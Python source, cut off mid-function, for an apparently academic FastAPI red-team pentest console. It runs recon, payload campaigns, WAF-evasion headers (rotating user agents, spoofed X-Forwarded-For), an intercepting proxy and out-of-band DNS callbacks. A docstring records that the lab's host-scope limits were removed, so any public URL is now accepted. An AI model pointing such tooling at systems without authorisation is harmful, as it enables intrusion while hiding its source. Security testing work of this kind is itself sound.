"""Standalone Black-Box Red Team Pentest Console (:8080).

Strictly isolated attacker-side FastAPI application inside ``attack-lab/``.
- ZERO imports from ``gateway`` or ``ml_engine``.
- ZERO access to Blue Team telemetry, SQLite logs, rule scores, or ML scores.
- Observes ONLY genuine black-box HTTP responses (status code, latency, body preview)
  and displays Red Team's own OpenAPI recon + Dueling-DQN Q(s, a) rankings.

Run:
    python attack-lab/web_ui.py
"""

from __future__ import annotations

import asyncio
import atexit
import json
import logging
import os
import random
import re
import secrets
import sys
import threading
import time
import urllib.parse
from pathlib import Path
from typing import Any

import httpx
import uvicorn
from fastapi import FastAPI, HTTPException, Query, Request
from fastapi.responses import HTMLResponse, Response, StreamingResponse
from pydantic import BaseModel, Field

_ATTACK_LAB_DIR = Path(__file__).resolve().parent
if str(_ATTACK_LAB_DIR) not in sys.path:
    sys.path.insert(0, str(_ATTACK_LAB_DIR))

from agent.crawler import Crawler, merge_endpoint_dicts  # noqa: E402
from agent.evasion import EvasionEngine, suggest_chain
from agent.exploits import LogicExploitEngine
from agent.oob import DELAY_PAYLOADS, DNSCallbackServer, OOBCallbackServer, build_dns_oob_payload, time_based_verdict
from agent.pentest_advisor import PentestDQNAdvisor
from agent.poc_generator import PoCGenerator
from agent.recon import APIReconAgent
from agent.store import RunStore  # noqa: E402
from agent.synthesizer import FALLBACK_TEST_CASES, OpenAPIPayloadSynthesizer
from agent.tools import (
    AuthSession,
    confirm_exploitation,
    needs_exploitation_confirmation,
    pick_user_agent,
    probe_websocket,
    random_xff_ip,
)
from agent.traffic_capture import TrafficCaptureStore
from environment.pentest_env import encode_pentest_state_64d, get_valid_actions_for_case

logger = logging.getLogger("attack_lab.web_ui")

_ADVISOR = PentestDQNAdvisor()
_EVASION_ENGINE = EvasionEngine()
_CAPTURE_STORE = TrafficCaptureStore()
_STEALTH_RNG = random.Random()
_OOB_SERVER: OOBCallbackServer | None = None
_OOB_LOCK = threading.Lock()
# Bảng listener DNS OOB theo (host, port): 1 cổng chỉ có 1 listener UDP
# (bind 2 lần cùng cổng sẽ làm query chỉ tới 1 socket), listener phục vụ
# nhiều domain cùng lúc. KHÔNG stop() server đang chạy khi stream khác
# mở — stream trước có thể đang wait_for_hit(); dọn khi process thoát.
_DNS_OOB_SERVERS: dict[tuple[str, int], DNSCallbackServer] = {}
_DNS_OOB_LOCK = threading.Lock()

# Phiên đăng nhập của console (RAM, không ghi đĩa/log): POST /api/auth/login
# tạo AuthSession + cookie jar, trả về session_id; GET /api/attack/stream
# chỉ nhận session_id, KHÔNG nhận mật khẩu/token trên URL nữa (trước đây
# auth_pass/auth_token đi qua query string GET và lộ vào access log).
_AUTH_SESSIONS: dict[str, dict[str, Any]] = {}
_AUTH_SESSIONS_LOCK = threading.Lock()
_AUTH_SESSION_TTL_S = 3600.0


def _prune_auth_sessions() -> None:
    now = time.monotonic()
    with _AUTH_SESSIONS_LOCK:
        for sid in [s for s, v in _AUTH_SESSIONS.items() if now - v["created_at"] > _AUTH_SESSION_TTL_S]:
            _AUTH_SESSIONS.pop(sid, None)


def _get_dns_oob_server(domain: str, port: int) -> DNSCallbackServer:
    """Lấy (hoặc tạo) DNS OOB listener cho (host, port).

    Stream khác domain nhưng cùng cổng dùng chung 1 listener (đăng ký
    domain thêm qua add_domain()); stream khác cổng có listener riêng.
    Không bao giờ stop() listener đang chạy ở đây — stream khác có thể
    đang wait_for_hit() trên nó; dọn dẹp khi process thoát (_stop_oob_server).
    """
    host = "0.0.0.0"
    with _DNS_OOB_LOCK:
        srv = _DNS_OOB_SERVERS.get((host, port))
        if srv is None or not srv.is_running:
            srv = DNSCallbackServer(host=host, port=port, domain=domain)
            srv.start()
            _DNS_OOB_SERVERS[(host, port)] = srv
        else:
            srv.add_domain(domain)
        return srv


def _stop_oob_server() -> None:
    """Dừng OOB callback server khi console tắt (hook atexit)."""
    global _OOB_SERVER
    with _OOB_LOCK:
        if _OOB_SERVER is not None:
            try:
                _OOB_SERVER.stop()
            except Exception:
                pass
            _OOB_SERVER = None
    with _DNS_OOB_LOCK:
        for _srv in list(_DNS_OOB_SERVERS.values()):
            try:
                _srv.stop()
            except Exception:
                pass
        _DNS_OOB_SERVERS.clear()


atexit.register(_stop_oob_server)


def _next_stealth_headers(rotate_ua: bool, xff_rotate: bool) -> dict[str, str]:
    """Header cho mỗi request trong console: xoay UA / XFF khi bật stealth."""
    headers = {"User-Agent": pick_user_agent(_STEALTH_RNG) if rotate_ua else "PBL6-RedTeam-Console/1.0"}
    if xff_rotate:
        headers["X-Forwarded-For"] = random_xff_ip(_STEALTH_RNG)
    return headers

DEFAULT_TARGET_URL = os.getenv("RED_TARGET_URL", "http://127.0.0.1:8000")
RED_HOST = os.getenv("RED_WEB_HOST", "127.0.0.1")
RED_PORT = int(os.getenv("RED_WEB_PORT", "8080"))
RED_PROXY_PORT = int(os.getenv("RED_PROXY_PORT", "8081"))
_CAPTURE_TARGET: str = DEFAULT_TARGET_URL.rstrip("/")


class ReconRequest(BaseModel):
    target_url: str = Field(..., min_length=1, max_length=512)
    spec_url: str | None = Field(default=None, max_length=512)
    campaign: str = Field(default="all", max_length=32)
    payload_variants: int = Field(default=1, ge=1, le=5)
    crawl: bool = Field(default=False)
    # Phiên đăng nhập tạo trước bằng POST /api/auth/login (trả session_id),
    # giống /api/attack/stream — để crawl trong recon dùng chung cookie/
    # token thay vì chạy ẩn danh dù người dùng đã điền auth.
    auth_session_id: str | None = Field(default=None, max_length=64)


class CaptureTargetRequest(BaseModel):
    target_url: str = Field(..., min_length=1, max_length=512)


def validate_http_url(raw_url: str) -> str:
    """Validate an http/https URL (scheme + hostname, no embedded credentials).

    KHÔNG còn giới hạn phạm vi host: công cụ chấp nhận mọi URL mà người vận
    hành nhập, kể cả host công khai. Người vận hành chỉ được quét/kiểm thử
    các hệ thống mà mình có quyền (scope đã duyệt / hệ thống của chính mình);
    mọi giới hạn lab cũ (localhost/RFC1918/RED_ALLOWED_HOSTS) đã gỡ bỏ theo
    lệnh của user ngày 01/12/2026.
    """
    cleaned = raw_url.strip().rstrip("/")
    parsed = urllib.parse.urlparse(cleaned)
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise HTTPException(status_code=400, detail="target_url/spec_url must be a valid http:// or https:// URL.")
    if parsed.username or parsed.password:
        raise HTTPException(status_code=400, detail="Embedded URL credentials are not allowed.")
    return cleaned


def _extract_json_keys(body_text: str) -> set[str]:
    """Return top-level JSON keys when body_text is a JSON object, else empty set."""
    if not body_text or not body_text.lstrip().startswith("{"):
        return set()
    try:
        parsed = json.loads(body_text)
        return {str(k) for k in parsed.keys()} if isinstance(parsed, dict) else set()
    except Exception:
        return set()


def classify_blackbox_verdict(
    status_code: int,
    body_text: str,
    bypass_keywords: list[str] | None = None,
    baseline: dict[str, Any] | None = None,
) -> str:
    """Infer pentest probe outcome purely from black-box HTTP status & response differential."""
    if status_code == 0:
        return "NETWORK_ERROR"
    if status_code == 403:
        return "BLOCKED"
    if status_code == 429:
        return "RATE_LIMITED"
    if status_code in (400, 422):
        return "REJECTED"
    if status_code in (404, 405):
        return "NOT_FOUND"
    if status_code >= 500:
        return "SERVER_ERROR"
    if 200 <= status_code < 300:
        if "[REDACTED" in body_text:
            return "BYPASSED_REDACTED"
        body_low = (body_text or "").lower()
        if baseline is not None:
            base_low = str(baseline.get("body_low") or "")
            base_keys: set[str] = set(baseline.get("json_keys") or set())
            base_len = int(baseline.get("length") or 0)
            base_status = int(baseline.get("status_code") or 0)
            probe_keys = _extract_json_keys(body_text)
            new_keys = probe_keys - base_keys
            matched_new_kw = bool(
                bypass_keywords
                and any(
                    str(kw).lower() in body_low and str(kw).lower() not in base_low
                    for kw in bypass_keywords
                    if kw
                )
            )
            matched_any_kw = bool(
                bypass_keywords and any(str(kw).lower() in body_low for kw in bypass_keywords if kw)
            )
            significant_growth = len(body_text or "") - base_len > max(120, int(base_len * 0.5))
            if matched_new_kw or new_keys or base_status >= 400 or (significant_growth and matched_any_kw):
                return "EXPLOITED"
            return "PASSED_WAF"
        if bypass_keywords and any(str(kw).lower() in body_low for kw in bypass_keywords if kw):
            return "EXPLOITED"
        return "PASSED_WAF"
    return f"HTTP_{status_code}"


def _build_http_request_parts(
    base_url: str,
    case: dict[str, Any],
    payload_value: str,
) -> tuple[str, str, dict[str, Any] | None, dict[str, Any] | None, dict[str, Any] | None, dict[str, Any] | None, str | None, dict[str, str] | None]:
    """Build URL, query params, JSON body, form body, files, raw content và headers cho một case.

    request_type "multipart" (file upload): files={param: (tên file, nội dung
    file, content-type)}, form_data mang các field còn lại.
    request_type "multipart-form": multipart tổng quát (không phải upload
    file) — payload là giá trị 1 field thường, files={param: (None, payload)}
    ép httpx dùng multipart/form-data.
    request_type "xml": content là toàn bộ body XML thô + header
    Content-Type: application/xml (payload không đóng gói JSON).
    request_type "graphql": json_data={"query": payload} (+ "variables" từ
    extra_fields nếu có) — payload là toàn bộ câu query GraphQL.
    """
    endpoint = str(case.get("endpoint") or "/")
    method = str(case.get("method") or "GET").upper()
    param_name = str(case.get("param_name") or "")
    request_type = str(case.get("request_type") or "query").lower()
    extra_fields = dict(case.get("extra_fields") or {})

    target_path = "/" + endpoint.lstrip("/")
    params: dict[str, Any] | None = None
    json_data: dict[str, Any] | None = None
    form_data: dict[str, Any] | None = None
    files: dict[str, Any] | None = None
    content: str | None = None
    headers: dict[str, str] | None = None

    if request_type == "multipart":
        content_multipart = case.get("upload_content") or '<?php echo "PBL6_UPLOAD"; ?>'
        content_type = case.get("upload_content_type") or "application/octet-stream"
        if param_name:
            files = {param_name: (str(payload_value), content_multipart, content_type)}
        form_data = dict(extra_fields) if extra_fields else None
    elif request_type == "multipart-form":
        form_data = dict(extra_fields) if extra_fields else None
        if param_name:
            files = {param_name: (None, str(payload_value))}
    elif request_type == "xml":
        content = str(payload_value)
        headers = {"Content-Type": "application/xml"}
    elif request_type == "graphql":
        json_data = {"query": str(payload_value)}
        if extra_fields:
            json_data["variables"] = dict(extra_fields)
    elif request_type == "path":
        placeholder = f"{{{param_name}}}" if param_name else ""
        if placeholder and placeholder in target_path:
            target_path = target_path.replace(placeholder, urllib.parse.quote(str(payload_value), safe=""))
        elif "{" in target_path and "}" in target_path:
            target_path = re.sub(r"\{[^}]+\}", urllib.parse.quote(str(payload_value), safe=""), target_path)
        if extra_fields:
            json_data = extra_fields
    elif request_type == "form" and method in ("POST", "PUT", "PATCH", "DELETE"):
        form_data = dict(extra_fields)
        if param_name:
            form_data[param_name] = payload_value
    elif request_type == "json" and method in ("POST", "PUT", "PATCH", "DELETE"):
        json_data = dict(extra_fields)
        if param_name:
            json_data[param_name] = payload_value
    else:
        params = dict(extra_fields)
        if param_name:
            params[param_name] = payload_value
        if not params:
            params = None

    return method, f"{base_url}{target_path}", params, json_data, form_data, files, content, headers


def _synthesize_cases(target_url: str, spec_url: str | None, campaign: str, payload_variants: int = 1, crawl: bool = False, auth: AuthSession | None = None, login_cookies: Any = None) -> tuple[dict[str, Any], list[dict[str, Any]]]:
    """Run Red Team OpenAPI recon, falling back to passive HTML/JS crawl when Swagger is hidden."""
    agent = APIReconAgent(
        target_base_url=target_url,
        spec_url_or_path=spec_url or None,
        timeout=8.0,
    )
    report_dict: dict[str, Any] | None = None
    try:
        report_dict = agent.run().to_dict()
    except Exception as exc:
        logger.info("OpenAPI recon unavailable for %s (%s); trying passive HTML/JS crawl.", target_url, exc)
        if not spec_url:
            try:
                crawled = agent.discover_from_html().to_dict()
                if crawled.get("endpoints"):
                    report_dict = crawled
            except Exception as crawl_exc:
                logger.info("Passive HTML/JS crawl failed for %s (%s).", target_url, crawl_exc)

    if report_dict is not None:
        # Crawler (tùy chọn): bổ sung endpoint cùng host mà OpenAPI bỏ sót.
        # Crawl dùng chung AuthSession của console khi có (login chạy trước recon); không có auth thì crawl ẩn danh như trước.
        # Cookie phiên đăng nhập (app cookie-session như Bookie Django) phải
        # đi qua client của Crawler: trước đây Crawler tạo client mới rỗng
        # cookie nên bị redirect về trang login. App token-auth không ảnh
        # hưởng (đã đi qua header Authorization của AuthSession).
        if crawl:
            try:
                crawl_client = None
                if login_cookies is not None:
                    crawl_client = httpx.Client(timeout=5.0, cookies=login_cookies)
                try:
                    crawled = Crawler(base_url=target_url, client=crawl_client, auth=auth, max_pages=20, max_depth=2).crawl()
                finally:
                    if crawl_client is not None:
                        crawl_client.close()
                report_dict["endpoints"] = merge_endpoint_dicts(
                    list(report_dict.get("endpoints") or []), list(crawled.to_dict().get("endpoints") or [])
                )
            except Exception as exc:
                logger.info("Crawl failed for %s (%s); dùng OpenAPI recon.", target_url, exc)
        synth = OpenAPIPayloadSynthesizer(report_dict)
        cases = synth.synthesize_test_cases(campaign=campaign or "all", payload_variants=payload_variants)
        spec_source = report_dict.get("spec_source", "none")
        endpoints = report_dict.get("endpoints", [])
        used_fallback = False
        if not cases:
            cases = OpenAPIPayloadSynthesizer._filter_campaign(list(FALLBACK_TEST_CASES), campaign)
            used_fallback = True
    else:
        cases = OpenAPIPayloadSynthesizer._filter_campaign(list(FALLBACK_TEST_CASES), campaign)
        spec_source = "blind_fallback"
        endpoints = []
        used_fallback = True

    meta = {
        "target_url": target_url,
        "spec_source": spec_source,
        "endpoints_discovered": len(endpoints),
        "cases_synthesized": len(cases),
        "used_fallback": used_fallback,
        "endpoints": endpoints,
    }
    return meta, cases


def _sse_frame(event_name: str, data: dict[str, Any]) -> str:
    return f"event: {event_name}\ndata: {json.dumps(data, ensure_ascii=False)}\n\n"


app = FastAPI(
    title="Red Team Black-Box Pentest Console",
    description="Standalone offensive AI testing console (no Blue Team telemetry coupling).",
    version="1.0.0",
)


@app.get("/", response_class=HTMLResponse)
async def index() -> HTMLResponse:
    html_out = _CONSOLES_HTML.replace("__DEFAULT_TARGET__", DEFAULT_TARGET_URL)
    html_out = html_out.replace("__PROXY_PORT__", str(RED_PROXY_PORT))
    return HTMLResponse(html_out)


@app.get("/api/status")
async def status() -> dict[str, Any]:
    return {
        "service": "red-team-console",
        "mode": "strict_black_box",
        "dqn_available": _ADVISOR.available,
        "dqn_backend": _ADVISOR.backend,
        "state_dim": 74,
        "action_dim": 36,
    }


class AuthLoginRequest(BaseModel):
    target_url: str = Field(..., min_length=1, max_length=512)
    login_path: str = Field(default="/api/v1/vulnerable/auth/login/", max_length=512)
    username: str = Field(default="", max_length=256)
    password: str = Field(default="", max_length=512)
    token: str | None = Field(default=None, max_length=4096)
    # Tiền tố proxy của WAF Gateway (mặc định "/api/proxy"): login đi qua
    # gateway như luồng tấn công chính. Bắn thẳng API gốc (:5000) thì gửi
    # "" vì :5000 không có route /api/proxy (gửi mặc định sẽ 404).
    proxy_prefix: str = Field(default="/api/proxy", max_length=64)


@app.post("/api/auth/login")
async def auth_login(req: AuthLoginRequest) -> dict[str, Any]:
    """Đăng nhập 1 lần, lưu phiên trong RAM, trả về session_id.

    Mật khẩu/token chỉ đi trong body POST (không qua URL, không vào log).
    Stream sau đó dùng ?auth_session_id=<id> thay cho auth_user/auth_pass.
    Phiên hết hạn sau 1 giờ (TTL) hoặc khi console restart.
    """
    target = validate_http_url(req.target_url)
    auth_session = AuthSession(
        base_url=target,
        login_path=req.login_path or "/api/v1/vulnerable/auth/login/",
        username=req.username or "",
        password=req.password or "",
        token=req.token or None,
        proxy_prefix=req.proxy_prefix,
    )
    login_cookies: Any = None
    async with httpx.AsyncClient(timeout=httpx.Timeout(connect=4.0, read=8.0, write=4.0, pool=4.0)) as _login_client:
        auth_ok = await auth_session.login_async(_login_client)
        login_cookies = getattr(_login_client, "cookies", None)
    if not auth_ok:
        raise HTTPException(status_code=401, detail="Login thất bại — kiểm tra username/password/token và proxy_prefix.")
    _prune_auth_sessions()
    session_id = secrets.token_hex(16)
    with _AUTH_SESSIONS_LOCK:
        _AUTH_SESSIONS[session_id] = {
            "auth": auth_session,
            "cookies": login_cookies,
            "target": target,
            "logged_in": True,
            "created_at": time.monotonic(),
        }
    return {"session_id": session_id, "logged_in": True, "has_token": bool(auth_session.token), "target_url": target}


@app.get("/api/runs")
async def list_runs(limit: int = Query(default=20, ge=1, le=100)) -> dict[str, Any]:
    """Lịch sử campaign run đã lưu (RunStore SQLite, mới nhất trước)."""
    try:
        store = RunStore()
        runs = store.list_runs(limit=limit)
        store.close()
    except Exception as exc:
        raise HTTPException(status_code=500, detail=f"Không đọc được runs.db: {exc}") from exc
    return {"count": len(runs), "runs": runs}


class WsProbeRequest(BaseModel):
    ws_url: str = Field(..., min_length=1, max_length=512)
    payload: str = Field(default="PBL6_WS_PROBE", max_length=4096)


@app.post("/api/ws/probe")
async def ws_probe(req: WsProbeRequest) -> dict[str, Any]:
    """Probe WebSocket tối thiểu: bắt tay, gửi payload, đọc 1 phản hồi.

    Đây là điểm vào đơn lẻ cho WS (nút WS Probe trên UI). Campaign chưa
    fuzz WS endpoint: recon chưa phát hiện ws:// nên chưa có case WS nào
    trong campaign — nối campaign-level WS là việc sau.
    """
    if not req.ws_url.startswith(("ws://", "wss://")):
        raise HTTPException(status_code=400, detail="ws_url phải bắt đầu bằng ws:// hoặc wss://.")
    return await probe_websocket(req.ws_url, req.payload)


@app.post("/api/recon")
async def run_recon(req: ReconRequest) -> dict[str, Any]:
    target = validate_http_url(req.target_url)
    spec = validate_http_url(req.spec_url) if req.spec_url and req.spec_url.strip() else None
    # Giải mã phiên đăng nhập giống /api/attack/stream: crawl trong recon
    # dùng chung AuthSession + cookie jar, khỏi chạy ẩn danh.
    auth_session: AuthSession | None = None
    login_cookies: Any = None
    if req.auth_session_id:
        _prune_auth_sessions()
        with _AUTH_SESSIONS_LOCK:
            _sess = _AUTH_SESSIONS.get(req.auth_session_id)
        if _sess is None:
            raise HTTPException(status_code=401, detail="auth_session_id không tồn tại hoặc đã hết hạn — gọi POST /api/auth/login trước.")
        if _sess["target"] != target:
            raise HTTPException(status_code=400, detail="auth_session_id thuộc target khác — đăng nhập lại cho target này.")
        auth_session = _sess["auth"]
        login_cookies = _sess["cookies"]
    meta, cases = await asyncio.to_thread(_synthesize_cases, target, spec, req.campaign, req.payload_variants, req.crawl, auth_session, login_cookies)
    return {**meta, "cases": cases}


@app.get("/api/capture/list")
async def capture_list() -> dict[str, Any]:
    items = _CAPTURE_STORE.list_entries()
    return {
        "proxy_url": f"http://{RED_HOST}:{RED_PROXY_PORT}",
        "target_url": _CAPTURE_TARGET,
        "count": len(items),
        "items": items,
    }


@app.post("/api/capture/target")
async def capture_set_target(req: CaptureTargetRequest) -> dict[str, str]:
    global _CAPTURE_TARGET
    _CAPTURE_TARGET = validate_http_url(req.target_url)
    return {"target_url": _CAPTURE_TARGET}


@app.post("/api/capture/clear")
async def capture_clear() -> dict[str, Any]:
    _CAPTURE_STORE.clear()
    return {"status": "ok", "count": 0}


@app.post("/api/capture/import-har")
async def capture_import_har(request: Request) -> dict[str, Any]:
    try:
        payload = await request.json()
    except Exception as exc:
        raise HTTPException(status_code=400, detail=f"Invalid JSON payload: {exc}") from exc
    if not isinstance(payload, dict):
        raise HTTPException(status_code=400, detail="HAR payload must be a JSON object.")
    target_origin = payload.get("target_origin") if isinstance(payload.get("target_origin"), str) else None
    try:
        imported = _CAPTURE_STORE.import_har(payload, target_origin=target_origin)
    except ValueError as exc:
        raise HTTPException(status_code=400, detail=str(exc)) from exc
    items = _CAPTURE_STORE.list_entries()
    return {"imported": imported, "count": len(items), "items": items}


capture_app = FastAPI(
    title="Red Team Intercepting Proxy",
    description="Burp/ZAP-style local intercepting proxy capturing real browser requests for replay fuzzing.",
    version="1.0.0",
)

_SKIP_REQ_HEADERS = {"host", "content-length", "accept-encoding", "connection", "keep-alive"}
_SKIP_RESP_HEADERS = {"content-encoding", "content-length", "transfer-encoding", "connection"}


@capture_app.api_route(
    "/{full_path:path}",
    methods=["GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS", "HEAD"],
)
async def intercept_proxy(full_path: str, request: Request) -> Response:
    norm_path = "/" + full_path.lstrip("/")
    query_str = request.url.query
    upstream_url = f"{_CAPTURE_TARGET}{norm_path}" + (f"?{query_str}" if query_str else "")

    body_bytes = await request.body()
    fwd_headers = {
        k: v for k, v in request.headers.items() if k.lower() not in _SKIP_REQ_HEADERS
    }

    async with httpx.AsyncClient(
        timeout=httpx.Timeout(connect=5.0, read=15.0, write=5.0, pool=5.0),
        follow_redirects=False,
    ) as client:
        try:
            upstream_resp = await client.request(
                method=request.method,
                url=upstream_url,
                headers=fwd_headers,
                content=body_bytes,
            )
        except Exception as exc:
            return HTMLResponse(
                f"<h3>Intercepting Proxy Error</h3><p>Cannot reach {upstream_url}: {exc}</p>",
                status_code=502,
            )

    req_type = "query"
    body_fields: dict[str, Any] = {}
    ctype = request.headers.get("content-type", "").lower()
    if body_bytes:
        if "application/json" in ctype:
            try:
                parsed_json = json.loads(body_bytes.decode("utf-8", errors="replace"))
                if isinstance(parsed_json, dict):
                    req_type = "json"
                    body_fields = parsed_json
            except Exception:
                pass
        elif "application/x-www-form-urlencoded" in ctype:
            req_type = "form"
            for k, vals in urllib.parse.parse_qs(
                body_bytes.decode("utf-8", errors="replace"),
                keep_blank_values=True,
            ).items():
                body_fields[k] = vals[0] if vals else ""

    _CAPTURE_STORE.record(
        method=request.method,
        path=norm_path,
        query_params=dict(request.query_params),
        request_type=req_type,
        body_fields=body_fields,
        headers=dict(request.headers),
        status_code=upstream_resp.status_code,
        source="proxy",
    )

    resp_headers: list[tuple[str, str]] = []
    for k, v in upstream_resp.headers.multi_items():
        lk = k.lower()
        if lk in _SKIP_RESP_HEADERS:
            continue
        if lk == "location" and v.startswith(_CAPTURE_TARGET):
            v = v[len(_CAPTURE_TARGET):] or "/"
        resp_headers.append((k, v))

    proxy_resp = Response(
        content=upstream_resp.content,
        status_code=upstream_resp.status_code,
    )
    for k, v in resp_headers:
        proxy_resp.headers.append(k, v)
    return proxy_resp


def _order_cases_with_planner(cases: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """Order cases deterministically: recon/GET probes first, authenticated/state-mutating steps later."""
    def _rank(case: dict[str, Any]) -> tuple[int, int]:
        has_auth = 1 if case.get("replay_headers") else 0
        method = str(case.get("method") or "GET").upper()
        verb_rank = 0 if method == "GET" else (1 if method == "POST" else 2)
        return (has_auth, verb_rank)

    return sorted(cases, key=_rank)


@app.get("/api/attack/stream")
async def attack_stream(
    target_url: str = Query(..., min_length=1, max_length=512),
    spec_url: str | None = Query(default=None, max_length=512),
    strategy: str = Query(default="dqn", pattern="^(dqn|random|static)$"),
    campaign: str = Query(default="all", max_length=32),
    source: str = Query(default="auto", pattern="^(auto|captured)$"),
    max_attempts: int = Query(default=3, ge=1, le=6),
    max_cases: int = Query(default=10, ge=1, le=30),
    delay_ms: int = Query(default=0, ge=0, le=2000),
    chain: str = Query(default="auto", pattern="^(auto|off)$"),
    rotate_ua: bool = Query(default=False),
    jitter_ms: int = Query(default=0, ge=0, le=2000),
    xff_rotate: bool = Query(default=False),
    blind: bool = Query(default=False),
    oob: bool = Query(default=False),
    oob_dns_domain: str | None = Query(default=None, max_length=253),
    oob_dns_port: int = Query(default=53, ge=1, le=65535),
    payload_variants: int = Query(default=1, ge=1, le=5),
    crawl: bool = Query(default=False),
    retries: int = Query(default=1, ge=0, le=3),
    concurrency: int = Query(default=1, ge=1, le=10),
    # Phiên đăng nhập tạo trước bằng POST /api/auth/login (trả session_id).
    # KHÔNG nhận auth_user/auth_pass/auth_token trên URL nữa: secret qua
    # query string sẽ lộ vào uvicorn access log + lịch sử trình duyệt.
    auth_session_id: str | None = Query(default=None, max_length=64),
) -> StreamingResponse:
    target = validate_http_url(target_url)
    spec = validate_http_url(spec_url) if spec_url and spec_url.strip() else None
    effective_attempts = 1 if strategy == "static" else max_attempts

    # Resolve phiên đăng nhập TRƯỚC khi bắt đầu stream (lỗi trả đúng HTTP
    # status, không bị nuốt trong SSE generator).
    auth_session: AuthSession | None = None
    auth_ok = False
    login_cookies: Any = None
    if auth_session_id:
        _prune_auth_sessions()
        with _AUTH_SESSIONS_LOCK:
            _sess = _AUTH_SESSIONS.get(auth_session_id)
        if _sess is None:
            raise HTTPException(status_code=401, detail="auth_session_id không tồn tại hoặc đã hết hạn — gọi POST /api/auth/login trước.")
        if _sess["target"] != target:
            raise HTTPException(status_code=400, detail="auth_session_id thuộc target khác — đăng nhập lại cho target này.")
        auth_session = _sess["auth"]
        login_cookies = _sess["cookies"]
        auth_ok = bool(_sess.get("logged_in"))

    async def event_gen():
        _ADVISOR.reset_session_bias()
        if source == "captured":
            captured_cases = _CAPTURE_STORE.to_test_cases(target, campaign=campaign)
            if captured_cases:
                cases = captured_cases
                recon_meta = {
                    "spec_source": "captured_traffic",
                    "endpoints_discovered": len(_CAPTURE_STORE.list_entries()),
                    "cases_synthesized": len(captured_cases),
                    "used_fallback": False,
                }
            else:
                recon_meta, cases = await asyncio.to_thread(_synthesize_cases, target, spec, campaign, payload_variants, crawl, auth_session, login_cookies)
        else:
            recon_meta, cases = await asyncio.to_thread(_synthesize_cases, target, spec, campaign, payload_variants, crawl, auth_session, login_cookies)
        selected_cases = _order_cases_with_planner(cases)[:max_cases]

        yield _sse_frame(
            "start",
            {
                "target_url": target,
                "strategy": strategy,
                "campaign": campaign,
                "delay_ms": delay_ms,
                "chain": chain,
                "stealth": {"rotate_ua": rotate_ua, "jitter_ms": jitter_ms, "xff_rotate": xff_rotate},
                "blind": blind,
                "oob": oob,
                "recon": {
                    "spec_source": recon_meta["spec_source"],
                    "endpoints_discovered": recon_meta["endpoints_discovered"],
                    "cases_selected": len(selected_cases),
                    "used_fallback": recon_meta["used_fallback"],
                },
            },
        )

        if auth_session is not None:
            yield _sse_frame(
                "auth",
                {"logged_in": auth_ok, "has_token": bool(auth_session.token)},
            )
        # Bộ đếm tổng dùng chung cho mọi case (stream song song cập nhật
        # trực tiếp — mỗi phép += là một biểu thức sync nên an toàn trong asyncio).
        totals: dict[str, Any] = {
            "sent": 0,
            "exploited": 0,
            "passed_waf": 0,
            "bypassed": 0,
            "blocked": 0,
            "rate_limited": 0,
            "other": 0,
            "latencies": [],
        }
        round_counter = [0]

        async with httpx.AsyncClient(timeout=httpx.Timeout(connect=4.0, read=8.0, write=4.0, pool=4.0), follow_redirects=False, cookies=login_cookies) as client:
            # Phiên đăng nhập đã thực hiện TRƯỚC recon (đầu event_gen)
            # để crawl dùng chung AuthSession; client chính dùng lại
            # cookie jar của client login (login_cookies).

            # Khóa refresh 401 cho chạy song song: nhiều coroutine cùng gặp
            # 401 sẽ cùng login lại (spam login / khóa tài khoản) nếu không
            # khóa; double-checked locking để chỉ 1 coroutine login lại.
            auth_lock = asyncio.Lock()

            def _with_auth(headers: dict[str, str]) -> dict[str, str]:
                if auth_session is not None:
                    for hk, hv in auth_session.auth_headers().items():
                        headers.setdefault(hk, hv)
                return headers

            async def _request_with_auth_retry(
                method: str, url: str, params: Any, json_data: Any, form_data: Any, headers: dict[str, str], files: Any = None, content: Any = None, content_headers: dict[str, str] | None = None
            ) -> httpx.Response:
                # Retry: lỗi mạng hoặc 429/5xx thì gửi lại (backoff hàm mũ,
                # mặc định 1 lần — param ?retries= trên stream).
                # content_headers (vd Content-Type: application/xml của case
                # request_type xml) gộp vào headers trước mỗi lần gửi.
                def _merged(h: dict[str, str]) -> dict[str, str]:
                    return {**(content_headers or {}), **h}

                last_exc: Exception | None = None
                for attempt in range(retries + 1):
                    old_token = auth_session.token if auth_session is not None else None
                    old_attempts = auth_session.login_attempts if auth_session is not None else 0
                    try:
                        resp = await client.request(
                            method=method, url=url, params=params, json=json_data, data=form_data, headers=_merged(headers), files=files, content=content
                        )
                    except Exception as exc:
                        last_exc = exc
                        if attempt < retries:
                            await asyncio.sleep(min(5.0, 0.5 * (2 ** attempt)))
                            continue
                        raise
                    if resp.status_code in (429, 500, 502, 503, 504) and attempt < retries:
                        await asyncio.sleep(min(5.0, 0.5 * (2 ** attempt)))
                        continue
                    # 401 → token hết hạn: login lại 1 lần rồi gửi lại đúng request.
                    # Ghi đè thẳng bằng update(): _with_auth dùng setdefault
                    # nên nếu dùng lại nó ở đây thì request gửi lại vẫn mang
                    # token CŨ đã hết hạn (header đã có sẵn Authorization).
                    # Khóa asyncio: coroutine khác có thể đã login lại trong
                    # lúc coroutine này chờ khóa — khi đó dùng phiên mới gửi
                    # lại, khỏi login lần nữa. App chỉ dùng cookie (token
                    # luôn None) thì nhận biết qua login_attempts tăng +
                    # logged_in.
                    if (
                        resp.status_code == 401
                        and auth_session is not None
                        and (auth_session.username or auth_session.password)
                    ):
                        _refreshed = False
                        async with auth_lock:
                            if (auth_session.token is not None and auth_session.token != old_token) or (
                                auth_session.login_attempts != old_attempts and auth_session.logged_in
                            ):
                                headers.update(auth_session.auth_headers())
                                _refreshed = True
                            elif await auth_session.refresh_async(client):
                                headers.update(auth_session.auth_headers())
                                _refreshed = True
                            else:
                                return resp
                        # Gửi lại request đích NGOÀI khóa: giữ khóa cả lúc
                        # gửi lại sẽ chặn mọi coroutine khác (nhất là khi
                        # request đích chậm).
                        if _refreshed:
                            resp = await client.request(
                                method=method, url=url, params=params, json=json_data, data=form_data, headers=_merged(headers), files=files, content=content
                            )
                    return resp
                raise last_exc if last_exc is not None else RuntimeError("request failed")

            async def _run_one_case(
                idx_case: int, case: dict[str, Any], totals: dict[str, Any], round_counter: list[int]
            ):
                """Chay mot case cua stream, yield (event, data) tung buoc.

                Tach khoi vong lap chinh de stream chay song song nhieu case
                (asyncio.gather + semaphore): moi case tu quan ly baseline,
                dot bien, blind/OOB; bo dem tong (totals) va round chung duoc
                cap nhat truc tiep (moi phep += la mot bieu thuc sync nen
                an toan trong asyncio).
                """
